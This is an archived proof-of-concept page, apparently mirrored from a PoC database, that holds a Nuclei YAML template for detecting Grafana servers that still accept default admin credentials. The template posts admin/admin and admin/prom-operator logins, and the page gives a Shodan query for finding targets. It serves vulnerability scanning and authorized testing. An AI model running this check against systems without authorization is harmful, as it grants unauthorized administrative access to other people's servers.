---
title: 'grafana-default-login: Grafana Default Login'
cve: ''
severity: 高危
type: ''
vendor: grafana
product: Grafana
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grafana/grafana-default-login.yaml
biupoc_url: https://poc.biu.life/ti/yW72w9NFZJRHYbfT_4qr2jmWvNi69j3u8kfafMFrtH7XriYO9vr_oB23diFPB_V7lqv5kg8JOrQg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grafana/grafana-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/grafana_default_login/
- https://signoz.io/guides/what-is-the-default-username-and-password-for-grafana-login-page/
- https://grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://github.com/ping-0day/templates/blob/main/grafana-default-login.yaml
- https://stackoverflow.com/questions/54039604/what-is-the-default-username-and-password-for-grafana-login-page
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://grafana.com/docs/grafana/latest/setup-grafana/configure-access/configure-authentication/grafana/
---

# grafana-default-login: Grafana Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yW72w9NFZJRHYbfT_4qr2jmWvNi69j3u8kfafMFrtH7XriYO9vr_oB23diFPB_V7lqv5kg8JOrQg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grafana
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Grafana default admin login credentials were detected.

## PoC

```yaml
id: grafana-default-login

info:
  name: Grafana Default Login
  author: pdteam
  severity: high
  description: Grafana default admin login credentials were detected.
  reference:
    - https://grafana.com/docs/grafana/latest/administration/configuration/#disable_brute_force_login_protection
    - https://stackoverflow.com/questions/54039604/what-is-the-default-username-and-password-for-grafana-login-page
    - https://github.com/grafana/grafana/issues/14755
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:grafana:grafana:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: title:"Grafana"
    product: grafana
    vendor: grafana
  tags: grafana,default-login,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Accept-Language: en-US,en;q=0.5
        Referer: {{BaseURL}}
        content-type: application/json

        {"user":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
        - admin
      password:
        - prom-operator
        - admin

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "grafana_session" # Login cookie
        part: header

      - type: word
        part: body
        words:
          - "Logged in" # Logged in keyword

      - type: status
        status:
          - 200
# digest: 490a00463044022014c874a60b3ef240fe9880b2bf53d7a9578a27f293c974e9cdec89673aa0e5af02204feb1f3c604d47aef55c26b304fe4e9fd8c514463c49957f57b275f1abbdceff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_grafana-default-login-grafana-default-login.yaml`](../../pocs/2025/2025_grafana-default-login-grafana-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grafana/grafana-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/grafana_default_login/
- https://signoz.io/guides/what-is-the-default-username-and-password-for-grafana-login-page/
- https://grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://github.com/ping-0day/templates/blob/main/grafana-default-login.yaml
- https://stackoverflow.com/questions/54039604/what-is-the-default-username-and-password-for-grafana-login-page
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.grafana.com/docs/grafana/latest/setup-grafana/sign-in-to-grafana/
- https://grafana.com/docs/grafana/latest/setup-grafana/configure-access/configure-authentication/grafana/
